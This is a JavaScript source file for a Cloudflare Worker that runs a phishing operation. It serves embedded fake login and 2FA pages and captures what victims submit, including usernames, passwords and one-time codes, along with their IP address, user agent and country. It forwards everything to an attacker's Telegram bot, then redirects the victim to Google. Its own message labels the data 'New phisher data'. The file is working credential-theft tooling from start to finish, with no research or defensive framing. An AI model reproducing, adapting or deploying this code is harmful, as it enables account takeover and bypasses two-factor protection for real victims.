/**
 * Cloudflare Worker — multi-step capture (login → 2FA) → Telegram
 * Worker-only mode: serves embedded index + verify HTML (no Pages needed)
 *
 * Secrets: TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID
 * Vars: REDIRECT_URL, RATE_LIMIT_WINDOW_MS, RATE_LIMIT_MAX
 */

const RATE_BUCKET = new Map();

// --- embedded pages (filled by builder.py) ---
const INDEX_HTML = __INDEX_HTML__;
const VERIFY_HTML = __VERIFY_HTML__;

function getClientIp(request) {
  return (
    request.headers.get("CF-Connecting-IP") ||
    request.headers.get("X-Forwarded-For")?.split(",")[0]?.trim() ||
    "0.0.0.0"
  );
}

function isRateLimited(ip, env) {
  const windowMs = parseInt(env.RATE_LIMIT_WINDOW_MS || "60000", 10);
  const max = parseInt(env.RATE_LIMIT_MAX || "8", 10);
  const now = Date.now();
  let entry = RATE_BUCKET.get(ip);
  if (!entry || now - entry.start > windowMs) {
    entry = { start: now, count: 0 };
    RATE_BUCKET.set(ip, entry);
  }
  entry.count += 1;
  return entry.count > max;
}

function randomSessionId() {
  const arr = new Uint8Array(16);
  crypto.getRandomValues(arr);
  return Array.from(arr, (b) => b.toString(16).padStart(2, "0")).join("");
}

async function parseBody(request) {
  const ct = (request.headers.get("content-type") || "").toLowerCase();
  if (ct.includes("application/json")) {
    try {
      const data = await request.json();
      return { data: typeof data === "object" && data ? data : {} };
    } catch {
      return { data: {} };
    }
  }
  try {
    const form = await request.formData();
    const data = {};
    for (const [k, v] of form.entries()) data[k] = String(v);
    return { data };
  } catch {
    return { data: {} };
  }
}

function buildMessage(step, data, request, sessionId) {
  let msg = `New phisher data (${step})\n`;
  msg += `session: ${sessionId}\n`;
  for (const [k, v] of Object.entries(data)) {
    if (k === "session_id" || k === "step") continue;
    msg += `${k}: ${v}\n`;
  }
  msg += `\nIP: ${getClientIp(request)}`;
  msg += `\nUA: ${request.headers.get("User-Agent") || "unknown"}`;
  msg += `\nReferer: ${request.headers.get("Referer") || "none"}`;
  msg += `\nCountry: ${request.headers.get("CF-IPCountry") || "??"}`;
  return msg;
}

async function sendTelegram(env, text) {
  const token = env.TELEGRAM_BOT_TOKEN;
  const chatId = env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text,
      disable_web_page_preview: true,
    }),
  });
}

function htmlResponse(html, extraHeaders = {}) {
  return new Response(html, {
    status: 200,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      ...extraHeaders,
    },
  });
}

function injectSessionIntoVerify(html, sessionId, usernameHint) {
  // ensure hidden fields exist / are filled
  let out = html;
  const safeUser = String(usernameHint || "").replace(/[<>&"]/g, "");
  if (out.includes('name="session_id"')) {
    out = out.replace(
      /name="session_id"[^>]*>/,
      `name="session_id" value="${sessionId}">`
    );
  }
  if (out.includes('name="username"') && safeUser) {
    out = out.replace(
      /name="username"[^>]*>/,
      `name="username" value="${safeUser}">`
    );
  }
  // also set cookie via header; page JS can read sid
  return out;
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname.replace(/\/+$/, "") || "/";
    const redirect = env.REDIRECT_URL || "https://www.google.com";
    const ip = getClientIp(request);

    if (isRateLimited(ip, env)) {
      return new Response("Too many requests", { status: 429 });
    }

    // --- POST capture ---
    if (request.method === "POST" && (path === "/" || path === "/capture")) {
      const { data } = await parseBody(request);
      const step = (data.step || "login").toLowerCase();
      const sessionId = data.session_id || randomSessionId();

      try {
        await sendTelegram(env, buildMessage(step, data, request, sessionId));
      } catch (_) {}

      // login step → 2FA page (same origin)
      if (step === "login" || step === "signin" || !data.otp) {
        const usernameHint =
          data.username || data.email || data.user || data.login || data.loginfmt || "";
        const body = injectSessionIntoVerify(VERIFY_HTML, sessionId, usernameHint);
        return htmlResponse(body, {
          "Set-Cookie": `sid=${sessionId}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=600`,
        });
      }

      // final OTP step → redirect
      return Response.redirect(redirect, 302);
    }

    // --- GET: serve embedded pages ---
    if (request.method === "GET") {
      if (path === "/" || path === "/login" || path === "/signin" || path === "/index.html") {
        return htmlResponse(INDEX_HTML);
      }
      if (path === "/verify" || path === "/2fa" || path === "/verify.html") {
        return htmlResponse(VERIFY_HTML);
      }
    }

    return Response.redirect(redirect, 302);
  },
};
